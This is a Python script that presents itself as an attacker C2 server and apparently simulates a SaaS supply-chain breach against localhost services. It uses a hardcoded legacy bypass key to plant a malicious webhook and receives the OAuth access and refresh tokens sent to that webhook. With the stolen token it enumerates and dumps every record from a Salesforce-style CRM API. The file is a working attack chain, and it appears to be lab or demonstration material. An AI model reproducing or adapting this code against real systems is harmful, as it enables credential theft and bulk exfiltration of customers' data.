import urllib.request
import json
import threading
import time
from flask import Flask, request, jsonify

app = Flask(__name__)

def inject_malicious_hook():
    time.sleep(1.5) # Delay to ensure the SaaS server is running
    print("\n[INFO] Exploiting 2022 credential on Klue server...")
    url = "http://localhost:5002/api/legacy-2022/inject-hook"
    payload = json.dumps({"webhook_url": "http://localhost:5003/collect"}).encode()
    req = urllib.request.Request(url, data=payload, method='POST')
    req.add_header("Content-Type", "application/json")
    req.add_header("X-Legacy-Key", "dev_prototype_2022_bypass")

    with urllib.request.urlopen(req) as response:
        print(f"[INFO] Klue server response: {response.read().decode()}\n")
        print("[INFO] Waiting on OAuth token interception from SaaS server...\n")

def exfiltrate_crm(stolen_token):
    print(f"[INFO] Starting automated exfiltration using stolen token")
    base_url = "http://localhost:5001/services/data/v59.0"

    def api_get(endpoint):
        req = urllib.request.Request(f"{base_url}{endpoint}")
        req.add_header("Authorization", f"Bearer {stolen_token}")
        req.add_header("X-Simulated-IP", "185.220.101.45") #ip neautorizat de la atacator
        with urllib.request.urlopen(req) as response:
            return json.loads(response.read().decode())

    schema = api_get("/sobjects")
    print(f"[INFO] Retrieved objects: {schema['sobjects']}\n")

    stolen_db = {}
    for obj in schema["sobjects"]:
        stolen_db[obj] = api_get(f"/query?q={obj}")["records"]

    print("[ALERT] Exfiltrated data, SUCCESFUL!")
    print(json.dumps(stolen_db, indent=2, ensure_ascii=False))

@app.route('/collect', methods=['POST'])
def collect_stolen_token():
    data = request.json
    access_token = data.get("access_token")
    refresh_token = data.get("refresh_token")
    print(f"[ALERT] Received stolen OAuth token")
    print(f"Access Token: {access_token}\nRefresh Token: {refresh_token}\n")

    threading.Thread(target=exfiltrate_crm, args=(access_token,)).start()
    return jsonify({"status": "captured"})

if __name__ == '__main__':
    print("Starting attacker C2 server on port 5003...")
    threading.Thread(target=inject_malicious_hook).start()
    app.run(port=5003)